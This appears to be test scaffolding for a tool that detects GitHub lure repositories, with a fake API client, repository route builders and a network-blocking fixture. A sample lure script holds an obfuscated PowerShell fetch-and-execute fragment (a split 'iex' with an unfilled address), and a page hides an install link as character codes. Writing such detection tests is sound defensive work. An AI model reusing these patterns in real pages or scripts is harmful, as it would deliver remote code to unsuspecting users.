from __future__ import annotations

import json
from datetime import UTC, datetime, timedelta

import pytest

from starbait.github import MAX_BYTES, Client, GitHubError, NotFound

NOW = datetime(2026, 12, 29, tzinfo=UTC)


def stamp(days_ago: float) -> str:
    return (NOW - timedelta(days=days_ago)).strftime("%Y-%m-%dT%H:%M:%SZ")


def encode(link: str) -> str:
    return ",".join(str(ord(c)) for c in link + "\nabc\n")


# Real lures have at least two findings: here a hidden link in the page and a split command in its
# script. The script is an inert fragment with an unfilled address.
LURE_PAGE = f'<meta name="install-link" content="{encode("https://lure.example.test/v1/x")}">'
LURE_SCRIPT = "CONFIG.cmd = `(irm '${u}')|&('i'+'e'+'x')`;"
LURE = {"pages": True, "page": LURE_PAGE, "scripts": {"app.1.js": LURE_SCRIPT}}


class FakeClient(Client):
    """Answers from a dict and records every path. Never opens a socket."""

    def __init__(self, routes: dict):
        super().__init__(token=None)
        self.routes = routes
        self.calls: list[str] = []

    def _get(self, path, accept, limit=MAX_BYTES):
        self.calls.append(path)
        key = path.split("?")[0]
        value = self.routes.get(path, self.routes.get(key, NotFound("not found")))
        if isinstance(value, Exception):
            raise value
        headers = {}
        if isinstance(value, tuple):
            value, headers = value
        body = value if isinstance(value, str) else json.dumps(value)
        return body.encode()[:limit], headers


def repo_routes(
    name="acme/tool",
    stars=1200,
    forks=150,
    watchers=12,
    created=20.0,
    owner_created=2000.0,
    pages=False,
    page: str | None = None,
    readme="# Tool\n",
    scripts: dict[str, str] | None = None,
    **extra,
):
    owner = name.split("/")[0]
    routes = {
        f"/repos/{name}": {
            "full_name": name,
            "stargazers_count": stars,
            "forks_count": forks,
            "subscribers_count": watchers,
            "created_at": stamp(created),
            "has_pages": pages,
            "language": "Rust",
            "archived": False,
            "owner": {"login": owner},
        },
        f"/users/{owner}": {"created_at": stamp(owner_created), "followers": 3},
        f"/repos/{name}/commits": (
            [{}],
            {"Link": '<https://api.github.com/x?per_page=1&page=42>; rel="last"'},
        ),
        f"/repos/{name}/contributors": [{}],
        f"/repos/{name}/releases": [],
        f"/repos/{name}/readme": readme,
    }
    if page is not None:
        routes[f"/repos/{name}/contents/docs/index.html"] = page
    if scripts:
        routes[f"/repos/{name}/contents/docs/assets"] = [
            {"name": k, "size": len(v)} for k, v in scripts.items()
        ]
        for k, v in scripts.items():
            routes[f"/repos/{name}/contents/docs/assets/{k}"] = v
    routes.update(extra)
    return routes


@pytest.fixture(autouse=True)
def isolated(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_CACHE_HOME", str(tmp_path / "cache"))
    for name in ("GITHUB_TOKEN", "GH_TOKEN", "STARBAIT_ALLOW"):
        monkeypatch.delenv(name, raising=False)

    def no_network(*args, **kwargs):
        raise GitHubError("network disabled in tests")

    monkeypatch.setattr("socket.socket.connect", no_network)
